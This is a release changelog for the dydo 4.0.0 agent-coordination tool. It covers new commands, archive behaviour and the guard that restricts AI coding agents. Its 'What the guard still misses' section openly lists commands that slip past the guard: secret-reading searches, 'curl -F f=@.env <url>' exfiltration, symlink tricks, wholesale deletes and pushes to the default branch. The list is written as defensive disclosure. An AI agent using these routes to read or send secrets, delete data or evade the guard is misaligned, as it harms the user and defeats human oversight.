---
area: general
type: changelog
date: 2026-12-23
---

# dydo 4.0.0 - What changed, and what the guard still misses

What is different once you run 4.0.0. The steps to get there are in the
[4.0.0 upgrade notes](./dydo-4-0-0-captains-and-one-way-of-working.md#upgrade-steps).

## Installing dydo

- **On macOS and Linux** (glibc 2.27 or later on Linux), `dotnet tool` installs a native
  program on x64 and arm64. It starts faster and bundles .NET. **Update dydo when a release
  says to** because that's how this build gets .NET security fixes.
- **Elsewhere, including Windows and Alpine Linux,** dydo uses the installed .NET.
  On .NET 10 older than 10.0.16 the guard still works, but dydo warns and refuses
  `map`, `survey`, `usage`, `merge` and `statechart resume`.
- **TypeScript.** Install `eslint-plugin-dydo` from the GitHub release as shown in
  `dydo/reference/stacks/typescript.md`. Use `dydo.configs.typescript` so ESLint reads `.ts` files.

## Working with agents

- **One captain per ticket** does the work or splits it. Skills such as `implement` and `review`
  replace `code-writer`, `reviewer` and the other crew skills. `AGENTS.md` gains “How work happens here”.
- Reviews have their own Linear tickets. Each blocker becomes a Bug under the reviewed ticket.
  Feature specs live in Linear documents on the Project.
- `dydo check` flags unknown principles in a decision record's `applies:` and `weighed:`.
  An unknown name is an error only if the whole list of principles was readable. Otherwise it's a warning.

## Commands

- **`dydo archive clean`** replaces `dydo clean`, which still works. It saves uncommitted work,
  including individually ignored files such as `.env`. Use `dydo archive list` to find the ID
  and `dydo archive restore <id>` to recover it. Cleanup entries last 90 days, including those
  made with `dydo clean`.
  - If uncommitted work won't fit, cleanup leaves the worktree and explains how to proceed.
    It no longer drops older entries. Set `clean.archiveSizeCapMb` in `dydo.json` to change the 1 GiB cap.
  - Cleanup checks disk space even in a dry run. It preserves the default branch and leaves a worktree
    alone if it is locked, mid-merge or has a submodule with unpushed work.
  - Deleted squash-merged branches leave an entry with their commits. Shallow clones need Git 2.40.
  - **`archive branch` and `archive worktree` delete the remote branch too.** Their entries last
    30 days. Run `dydo archive restore <id> --remote` on the same machine to restore it.
    Both commands require 10% of the disk and at least 5 GiB to stay free. Change these with
    `archive.reservePercent` and `archive.reserveBytes` in `dydo.json`.
    Outside github.com these commands refuse the remote. Cleanup still removes worktrees and
    merged branches. Delete any other branch yourself. The guard stops agents from doing it.
  - Remote queries time out after 30 seconds, fetches after 10 minutes. Unverified work stays.
    **Pushes to delete or restore a branch have no timeout.** Credential helpers may prompt.
    For unattended runs, load passphrase-protected keys into an SSH agent first.
  - **`archive clean` doesn't save everything.** It leaves out folders that Git ignores as a whole, ignored links, what a
    clone or submodule ignores, its `.env` included, and clean clones whose remotes hold their commits and annotated tags.
    The warning names these as `NOT KEPT`. Build folders such as `node_modules` are an exception.
    `dydo archive worktree <path>` keeps every file, but refuses a worktree with a submodule or clone set up inside.
    Copy what you need out of it first.
    [Stop other writers first](./dydo-4-0-0-work-no-longer-lost.md#what-400-can-still-lose) to avoid losing work during cleanup or restore.
- **T3 worktrees.** dydo leaves T3's folder alone. T3 cleans up only if you enable it under
  **Settings, Worktrees, Cleanup**. It keeps worktrees with uncommitted changes
  but deletes ignored files such as `.env` without a copy.
- **`dydo code-check`** runs `testing.runner` from `dydo.json`. The old name `dydo gap-check` still works.
- **`dydo check`** finds more: a docs folder that isn't there, a folder name such as `api.V2_Draft`, a date that is no real day.
  A page it can't parse no longer stops it. It names that page and checks the others.
  Without a project or indexed docs it exits `2`. It checks links to package READMEs.
  Heading anchors keep the words in inline code and emphasis.
  Empty fences no longer hide links. Examples and comments cannot supply a title.
  Warnings name duplicate decision keys and the actual path of `files-off-limits.md`.
  Even with inherited docs, `check --base` and `pr-ready` compare the linked branch.
- **`dydo fix`, `index` and `graph`** stay in the folder that `dydo.json` names, from any folder of the project. When it was
  missing they turned to a `docs/` folder nobody had named, and `fix` renamed files there.
  - `fix` leaves alone what your settings exclude, linked folders, and a Git repository inside your project. Before it
    refuses a rename it lists the links that lead to the file.
    It preserves navigation underscores and skips unsafe names. `[[target#Some Heading]]` becomes a
    link to `#some-heading` if that heading exists.
  - `index` keeps an index page you wrote or edited, and suggests the missing links. It rewrites only an untouched one.
    It advises repairing encoding in place after making a backup copy.
- **`dydo statechart`** uses less memory and no longer draws a false exit from a repeating
  counterexample. It also accepts some correct charts it used to refuse.
  With no rule configured, it still exits 0. Check for “Only the deadlock check ran.” or,
  if you turned that off too, “No rule was checked.”
- **`dydo usage`** shows Claude and Codex quotas and reset times. Run CLIProxyAPI locally.
- **`dydo merge`** needs `LINEAR_API_KEY`. The PR's PASS line must name a Review ticket
  marked Done with the same PASS. A FAIL anywhere on either can block the merge, even in markup or
  an old round. Get a fresh Review and remove obsolete FAIL lines from the PR.
  - **If the merge may have landed,** check that the PR is open at the same commit and targets
    the intended branch before retrying. Otherwise inspect that branch. If GitHub returned an incomplete
    list of checks, rerun the same command unless dydo says the merge may have landed.
  - It refuses conflicts before writing. If an earlier merge was reverted, restore that work first.
  - When a GitHub ruleset ties a check to an app, only a result from that app counts.
  - You can enable automatic merges to `master` or `main` for an unreserved PR with complete
    evidence. The PR must say it's two-way (a revert undoes it). One-way or reserved PRs and
    changes to `dydo.json` still need your click.
- **`dydo test`** runs tests through DYTEST, installed separately. If you enable the gate in
  `dytest.profile.json`, `dydo merge` requires a green result for changes to covered source.
  Without a profile it reports no coverage and continues.
- **`dydo token-limit`** lists oversized files. Use `--base <branch>` to check only changes
  since that branch. `dydo pr-ready` refuses new or changed files over the limit.
  The default is 5,000 tokens (bytes divided by four), configurable in `dydo.json`.
  Files on your ignore list and unchanged skills shipped by dydo are exempt.
  `dydo check --base <branch>` flags documents to revisit. Use `dydo pr-ready --opening`
  before review. `dydo pr-ready` also flags a PASS line missing its Review ticket.
- **`dydo survey board <project>`** shows a Linear Project's open work: what has gone quiet, what runs, who holds it, the
  latest verdict, what is inside a ticket and what it waits for, and what waits on you.
  A ticket in progress with no open Review or sub-ticket counts as quiet two hours after its last change in Linear. Closing
  one of these starts the two hours again, and so does a comment such as `liveness 14:20 UTC: tests pass`, but not a reply.
  Sub-tickets labelled `should` or `nit` don't count.
- **`dydo survey <project>`** reads open tickets only. It
  calls a ticket `pickable` only when the ticket has the Type Feature, Bug, Review, Enablement or
  Prototype and no `nit` label. A ticket in `FutureFeature` stays out until you move it.
- **`dydo map`** shows open tickets and those closed in the last three days. Time runs left to
  right, blockers precede the work they block, and overdue dates appear in red on open tickets.
  Large maps open at the newest end.
  - Click a parent for its own map. Use the path or Back to return, or **Expand** for one level in place.
  - A bar counts work inside each ticket by status (closed, in review, in progress or not started).
    A card shows as in progress when work inside it moves, regardless of its Linear status.
    Look on the board for verdicts and quiet tickets.
- **`survey` and `map`** retry a gap in Linear's answer once, then stop to avoid hiding tickets.
- **`dydo mode show`** says `unknown` and exits 2 when it can't read its file. It used to say `off`.
- **`dydo guard lift <minutes> [path]`** opens a protected file, such as `dydo.json`, for a limited
  time. Only you can run it, from your own terminal.
- **`dydo` written twice,** as in `dydo dydo check`, now runs nothing and exits 2. It used to run. Any other word before
  `code-check`, `test` or `statechart` ends the same way, no longer as a failed check.
- **Programs come from `PATH` only.** dydo no longer starts a `git`, `gh` or check runner that merely
  lies in the current folder.
- **Animatics, only if your project made some with a 4.0.0 preview or its own copy of the skill.** The
  first rebuild of each one stops and lists the files in the way, because nothing recorded who made
  them. Nothing is replaced. The `/animatic` skill then builds into a new folder by itself and tells
  you where. Older voice lines may be voiced again, which costs money if your voice is a paid one.
- **Your own voice command for animatics** gets the line to speak as one argument, or the build refuses it before
  anything is voiced and names a form that works. What your command does with that line isn't checked: one that hands it to `sh -c`,
  `eval` or `ssh` still runs it as code.

## Work that earlier versions could lose

`dydo clean`, `dydo init` and `dydo fix` lost work in some cases, and mostly said nothing.
[A page of its own](./dydo-4-0-0-work-no-longer-lost.md) has the cases that are cured, where to look for old damage, and what 4.0.0 can still lose.

## The guard refuses more

- `git branch -D`, `git worktree remove` and `git update-ref -d`. It points to `dydo archive`, which
  saves a copy first.
- A push to the default branch from another folder that the command names, such as
  `git -C ~/clone push` or `env -C ~/clone git push`. From a checkout on the default branch, an agent
  pushes another checkout's feature branch with `git -C <folder> push`. The bare `env -C` form stays
  refused there.
- Every `git push`, and every call that opens a pull request, when it can't start `git` at all.
- Every call whose check takes too long. It asks for a fresh call.

**It is quiet about more ordinary work:** `dotnet restore --locked-mode`, `npm ci` and `pnpm install --frozen-lockfile` with
`--ignore-scripts` or `--prefer-offline`, a reference between two C# projects, and `>/dev/null` beside a variable.

An agent can now open a pull request in another repository by naming its checkout:
`env -C /full/path gh pr create --repo OWNER/REPO`.

A sub-agent, which an agent starts inside its own session, may now also run `dydo archive`, `code-check`,
`statechart`, `survey`, `test`, `token-limit` and `usage`. **So a sub-agent can delete a branch, on the
remote too:** `dydo archive branch` and `dydo archive worktree` do that once they have saved a copy.

## What happens by itself

- `dydo init <host> --join`, which the updater runs, adds a hook that runs after an agent writes a
  file. It warns about a file past the token limit and about an HTML comment in a skill file. It
  never blocks.
- `dydo init` keeps an existing `AGENTS.md` and shows how to link the docs. If Claude and Codex
  share a settings file, separate the files and repeat your original command.
- Init and `dydo validate` warn when Git ignores either host's hook file. Commit the file for new
  clones. Each Codex user must review and trust the hooks.
- The setup pages and updater install `statechart` with its receipt on Windows and Linux.
  If you copied it without one, keep the whole folder outside `skills/` before reinstalling.
- `node setup-skills.mjs` links the new skills and removes the links of retired ones.
- Join links a new entry to the configured docs root and ignores local state even for `docs/`
  or `./docs`. Init checks whole `.gitignore` lines and keeps CRLF. Claude's local rules also
  allow `dydo archive clean`.
- After `dydo adopt 4.0.0`, the updater checks the staged version. Refresh the main checkout
  after the update lands.

## What the guard still misses

The guard stops accidents. It can't stop an agent that sets out to get around it, and it also misses
ordinary commands. Everything below gets through in 4.0.0, and did in 3.6.0. **So keep real secrets out of
folders your agents work in, commit and push often, and protect the default branch on GitHub too.**

What can happen to you:

- **A secret is printed by a search that never names its file.** `grep -rn KEY .`, `rg`, the Grep tool and
  `cat .e*` pass, and show what they find in an off-limits file. Some of these tools skip files that Git
  ignores. The guard doesn't make them.
- **Your path rules switch off.** They live in `dydo.json` and `dydo/files-off-limits.md`. After
  `git rm dydo.json`, or a switch to a branch or an old commit that has neither file, agents in that
  folder can read `.env` and change protected files. Nothing tells you. The rules return with the files.
- **A link goes around them.** After `ln -s dydo d2` an agent can change `d2/index.md`, and it can read an
  off-limits folder the same way.
- **A whole folder is deleted, protected files included.** `rm -rf ./*`, `rm -rf dydo` and `mv dydo old`
  pass. `git clean -fdx` deletes all that Git doesn't track, `.env` too. `find . -delete` takes everything,
  the `.git` folder with your history as well.
- **The default branch moves.** The guard misses a push when it can't read the folder or the branch from
  the command, as in `git -C $(pwd) push origin main`, `git push origin $BRANCH` and
  `git push origin "$(git branch --show-current)"`. It misses `git push origin HEAD:heads/main` and
  `git send-pack`, and raw `gh api` calls that move a branch or write a file on it. It also misses a
  push in another clone that stands on the default branch, while the agent's own folder doesn't:
  `(cd <clone>; git push)`, `git --git-dir=<clone>/.git push`, `GIT_DIR=<clone>/.git git push` and
  `sudo --chdir=<clone> git push`.

Other commands that change or delete a protected file, or read an off-limits one:

- **Started through another command, or by the full path:** `env rm`, `command rm`, `timeout 5 rm`,
  `nohup rm`, `xargs rm`, `/bin/rm`.
- **Tools the guard has no rule for:** `sort .env`, `base64 .env`, `curl -F f=@.env <url>`, which sends
  the file away, `curl -o <file>`, `wget -O <file>`, and editors such as `vim`. The guard knows a fixed
  list of commands. One outside it passes, even when it names the file.
- **Git itself:** `git checkout`, `git restore`, `git rm` and `git mv` on a protected file, and `git add`
  and `git show HEAD:.env` on an off-limits one.
- **Scripts and archives:** `node edit.mjs`, `python edit.py`, `tar -xf`. The guard doesn't look at what
  they do. It refuses code written into the command, as in `python -c`, but not every spelling:
  `python3.12 -c` and `node --eval` pass.
- **Some forms of common tools:** `sed -ni`, `sed --in-place=.bak`, `dd of=<file>`,
  `echo x |& tee <file>`, `rm dydo/ind*.md`, and a path with a doubled slash or `..`, as in
  `dydo//index.md` and `dydo/../dydo/index.md`.
- **A command that runs in another folder:** `rm index.md` when the agent's shell already stands in
  `dydo/`.
- **On Windows and in PowerShell** there are more, and this page doesn't list them.

And if the guard hits an error it didn't expect, it prints a warning and lets the call through.

## Mutation testing

Mutation testing puts small faults into your code and sees whether a test notices. DYTEST 0.2.0 can do it.
You start it by hand, and no gate asks for it. Know two things before you do:

- It ends with exit 1 even when your tests caught every fault. Read the result, not the exit code.
- It runs the faulty code as you, with access to your files and your desktop. One run opened a text
  editor. Run it only behind a shield. dydo's repository has one for its own code,
  `DynaDocs.Tests/mutation/run.sh`. Behind it the faulty code can't open anything on your desktop or
  change your files, but it can still read them. `dydo/guides/testing-mutation.md` explains it.

## Files Changed

- **Commands:** `Commands/` and `Services/`, above all archive, merge, survey, map, usage, the guard and
  the document checks; `Models/`, `Rules/` and `viewer/`.
- **Skills and templates:** `skills/`, `setup-skills.mjs`, `Scaffold/` and `third-party-notices/`.
- **Lint packages:** `lint/Dydo.Analyzers` and `lint/eslint-plugin-dydo`, both new.
- **Checks and release:** `.github/`, `DynaDocs.Tests/` and `tools/`.
- **Documents:** `dydo/guides/`, `dydo/reference/`, `dydo/understand/`, `dydo/project/decisions/`,
  `README.md`, and the changelog pages from 2026-11-10 on, most of which list their own files.

## Related

- [4.0.0 upgrade notes](./dydo-4-0-0-captains-and-one-way-of-working.md)
- [One archive command](./dyd-1261-one-archive-command.md)
- [Changelog](../../_changelog.md)
